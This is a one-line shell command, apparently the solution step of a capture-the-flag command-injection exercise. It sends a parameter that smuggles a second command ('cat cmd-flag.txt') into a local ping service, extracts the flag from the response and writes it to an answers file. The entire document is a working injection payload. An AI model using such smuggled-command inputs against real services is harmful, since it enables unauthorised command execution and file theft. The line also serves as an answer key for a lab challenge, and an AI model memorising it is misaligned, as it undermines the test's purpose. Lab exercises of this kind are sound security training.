cd ~/work && curl -s -G --data-urlencode "host=127.0.0.1;cat cmd-flag.txt" http://127.0.0.1:8080/ping | grep -o "FLAG{[^}]*}" > answers/cmdi-flag.txt
